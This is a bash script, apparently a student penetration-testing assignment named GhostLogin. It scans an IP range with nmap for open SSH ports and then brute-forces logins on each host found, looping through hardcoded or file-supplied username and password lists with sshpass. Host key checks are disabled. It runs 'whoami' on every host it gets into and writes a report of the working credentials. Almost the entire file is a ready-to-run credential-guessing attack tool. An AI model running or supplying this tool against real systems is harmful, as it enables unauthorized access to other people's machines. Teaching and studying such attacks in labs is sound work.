#!/bin/bash

# ============================================================
# Project: GhostLogin
# Student Name: Haim Biton
# Student Code: S6
# Class Code: TMagen773647
# Lecturer: Eliran
#
# Creativity Improvement:
#   Per-host and total authentication attempt counters.
#
# Usage:
#   ./ghostlogin_final.sh <IP-or-CIDR>
#   ./ghostlogin_final.sh <IP-or-CIDR> <credentials-file>
#
# Custom credentials file format:
#   [users]
#   admin
#   guest
#
#   [passwords]
#   Admin123
#   guest123
# ============================================================

KALI_IP="192.168.159.128"

USERS=(
    "guest"
    "admin"
    "HAIM"
    "test"
    "Biton"
    "Moti"
)

PASSWORDS=(
    "guest123"
    "Admin123"
    "qwerty123"
    "password1234!"
    "test123"
    "words12"
    "motilohim1"
    "eliran4"
)

REPORT="ghostlogin_report_$(date +%Y%m%d_%H%M%S).txt"
SSH_HOSTS=$(mktemp)
CUSTOM_USERS=$(mktemp)
CUSTOM_PASSWORDS=$(mktemp)

cleanup() {
    rm -f "$SSH_HOSTS" "$CUSTOM_USERS" "$CUSTOM_PASSWORDS"
}
trap cleanup EXIT

validate_target() {
    local TARGET="$1"
    local IP="${TARGET%%/*}"
    local PREFIX=""

    if [[ "$TARGET" == */* ]]; then
        PREFIX="${TARGET##*/}"
        if [[ ! "$PREFIX" =~ ^[0-9]+$ ]] || (( PREFIX < 0 || PREFIX > 32 )); then
            return 1
        fi
    fi

    IFS='.' read -r O1 O2 O3 O4 EXTRA <<< "$IP"

    if [[ -n "$EXTRA" || -z "$O1" || -z "$O2" || -z "$O3" || -z "$O4" ]]; then
        return 1
    fi

    for OCTET in "$O1" "$O2" "$O3" "$O4"; do
        if [[ ! "$OCTET" =~ ^[0-9]+$ ]]; then
            return 1
        fi

        if (( 10#$OCTET > 255 )); then
            return 1
        fi
    done

    return 0
}


prepare_custom_credentials() {
    local FILE="$1"
    local LINE
    local SECTION=""
    local USER_COUNT=0
    local PASSWORD_COUNT=0
    local LINE_NUMBER=0

    if [[ ! -f "$FILE" ]]; then
        echo "[-] Credentials file does not exist: $FILE"
        return 1
    fi

    if [[ ! -r "$FILE" ]]; then
        echo "[-] Credentials file is not readable: $FILE"
        return 1
    fi

    if [[ ! -s "$FILE" ]]; then
        echo "[-] Credentials file is empty: $FILE"
        return 1
    fi

    : > "$CUSTOM_USERS"
    : > "$CUSTOM_PASSWORDS"

    while IFS= read -r LINE || [[ -n "$LINE" ]]; do
        LINE_NUMBER=$((LINE_NUMBER + 1))

        # Ignore empty lines and comments.
        [[ -z "$LINE" || "$LINE" =~ ^[[:space:]]*# ]] && continue

        case "$LINE" in
            "[users]")
                SECTION="users"
                continue
                ;;
            "[passwords]")
                SECTION="passwords"
                continue
                ;;
        esac

        if [[ "$SECTION" == "users" ]]; then
            printf '%s\n' "$LINE" >> "$CUSTOM_USERS"
            USER_COUNT=$((USER_COUNT + 1))
        elif [[ "$SECTION" == "passwords" ]]; then
            printf '%s\n' "$LINE" >> "$CUSTOM_PASSWORDS"
            PASSWORD_COUNT=$((PASSWORD_COUNT + 1))
        else
            echo "[-] Invalid credentials file format near line $LINE_NUMBER."
            echo "    Use [users] and [passwords] sections."
            return 1
        fi
    done < "$FILE"

    if (( USER_COUNT == 0 )); then
        echo "[-] No usernames found in credentials file."
        return 1
    fi

    if (( PASSWORD_COUNT == 0 )); then
        echo "[-] No passwords found in credentials file."
        return 1
    fi

    echo "[*] Loaded $USER_COUNT username(s) and $PASSWORD_COUNT password(s) from file."
    return 0
}

if [[ $# -lt 1 || $# -gt 2 ]]; then
    echo "Usage:"
    echo "  $0 <IP-or-CIDR>"
    echo "  $0 <IP-or-CIDR> <credentials-file>"
    exit 1
fi

TARGET="$1"
CREDENTIAL_FILE="${2:-}"
CREDENTIAL_MODE="builtin"

if ! validate_target "$TARGET"; then
    echo "[-] Invalid IPv4/CIDR target: $TARGET"
    exit 1
fi

for CMD in nmap sshpass ssh grep awk sort date wc; do
    if ! command -v "$CMD" >/dev/null 2>&1; then
        echo "[-] Missing dependency: $CMD"
        exit 1
    fi
done

if [[ -n "$CREDENTIAL_FILE" ]]; then
    if ! prepare_custom_credentials "$CREDENTIAL_FILE"; then
        exit 1
    fi
    CREDENTIAL_MODE="custom-file"
fi

echo "[*] Target: $TARGET"
echo "[*] Credential mode: $CREDENTIAL_MODE"

if [[ "$CREDENTIAL_MODE" == "builtin" ]]; then
    echo "[*] Username count: ${#USERS[@]}"
    echo "[*] Password count: ${#PASSWORDS[@]}"
else
    echo "[*] Credential file: $CREDENTIAL_FILE"
    echo "[*] Username count: $(wc -l < "$CUSTOM_USERS")"
    echo "[*] Password count: $(wc -l < "$CUSTOM_PASSWORDS")"
fi
echo
echo "[*] Scanning for SSH (TCP/22)..."

nmap -p 22 --open -oG - "$TARGET" 2>/dev/null \
    | awk '/22\/open/ {print $2}' \
    | grep -v "^$KALI_IP$" \
    | sort -u > "$SSH_HOSTS"

if [[ ! -s "$SSH_HOSTS" ]]; then
    echo "[-] No SSH hosts found."
    {
        echo "GhostLogin Report"
        echo "Target: $TARGET"
        echo "Kali IP: $KALI_IP"
        echo "Credential mode: $CREDENTIAL_MODE"
        echo "Time: $(date)"
        echo "----------------------------------------"
        echo "No SSH hosts found."
    } > "$REPORT"

    echo "[*] Report saved to: $REPORT"
    exit 0
fi

echo "[+] SSH hosts found:"
cat "$SSH_HOSTS"

TOTAL_ATTEMPTS=0
SUCCESS_COUNT=0
FAILED_HOSTS=0

{
    echo "GhostLogin Report"
    echo "Target: $TARGET"
    echo "Kali IP: $KALI_IP"
    echo "Credential mode: $CREDENTIAL_MODE"
    echo "Time: $(date)"
    echo "----------------------------------------"
} > "$REPORT"

while IFS= read -r IP; do
    echo
    echo "[*] Testing username/password combinations on $IP..."

    FOUND=0
    FOUND_USER=""
    OUTPUT=""
    ATTEMPTS_FOR_HOST=0

    if [[ "$CREDENTIAL_MODE" == "builtin" ]]; then
        for USERNAME in "${USERS[@]}"; do
            for PASSWORD in "${PASSWORDS[@]}"; do
                ATTEMPTS_FOR_HOST=$((ATTEMPTS_FOR_HOST + 1))
                TOTAL_ATTEMPTS=$((TOTAL_ATTEMPTS + 1))

                echo "[*] Attempt $ATTEMPTS_FOR_HOST -> user: $USERNAME"

                OUTPUT=$(
                    sshpass -p "$PASSWORD" ssh -n \
                        -o StrictHostKeyChecking=no \
                        -o UserKnownHostsFile=/dev/null \
                        -o ConnectTimeout=5 \
                        -o PreferredAuthentications=password \
                        -o PubkeyAuthentication=no \
                        "$USERNAME@$IP" "whoami" 2>/dev/null
                )
                STATUS=$?

                if [[ $STATUS -eq 0 ]]; then
                    FOUND=1
                    FOUND_USER="$USERNAME"
                    echo "[+] Valid credential found for $USERNAME@$IP"
                    echo "[+] Remote command output: $OUTPUT"
                    break 2
                fi
            done
        done
    else
        while IFS= read -r USERNAME; do
            while IFS= read -r PASSWORD; do
                ATTEMPTS_FOR_HOST=$((ATTEMPTS_FOR_HOST + 1))
                TOTAL_ATTEMPTS=$((TOTAL_ATTEMPTS + 1))

                echo "[*] Attempt $ATTEMPTS_FOR_HOST -> user: $USERNAME"

                OUTPUT=$(
                    sshpass -p "$PASSWORD" ssh -n \
                        -o StrictHostKeyChecking=no \
                        -o UserKnownHostsFile=/dev/null \
                        -o ConnectTimeout=5 \
                        -o PreferredAuthentications=password \
                        -o PubkeyAuthentication=no \
                        "$USERNAME@$IP" "whoami" 2>/dev/null
                )
                STATUS=$?

                if [[ $STATUS -eq 0 ]]; then
                    FOUND=1
                    FOUND_USER="$USERNAME"
                    echo "[+] Valid credential found for $USERNAME@$IP"
                    echo "[+] Remote command output: $OUTPUT"
                    break 2
                fi
            done < "$CUSTOM_PASSWORDS"
        done < "$CUSTOM_USERS"
    fi

    if [[ $FOUND -eq 1 ]]; then
        SUCCESS_COUNT=$((SUCCESS_COUNT + 1))
        {
            echo "$IP | SSH ACCESS: SUCCESS"
            echo "User: $FOUND_USER"
            echo "Remote command: whoami"
            echo "Output: $OUTPUT"
            echo "Attempts: $ATTEMPTS_FOR_HOST"
            echo "----------------------------------------"
        } >> "$REPORT"
    else
        FAILED_HOSTS=$((FAILED_HOSTS + 1))
        echo "[-] No valid credentials found for $IP"
        {
            echo "$IP | SSH ACCESS: FAILED"
            echo "Attempts: $ATTEMPTS_FOR_HOST"
            echo "----------------------------------------"
        } >> "$REPORT"
    fi

done < "$SSH_HOSTS"

SSH_HOST_COUNT=$(wc -l < "$SSH_HOSTS")

{
    echo
    echo "Summary"
    echo "SSH hosts found: $SSH_HOST_COUNT"
    echo "Successful hosts: $SUCCESS_COUNT"
    echo "Failed hosts: $FAILED_HOSTS"
    echo "Total credential attempts: $TOTAL_ATTEMPTS"
} >> "$REPORT"

echo
echo "=== Assessment complete ==="
echo "[*] Report saved to: $REPORT"
echo
cat "$REPORT"
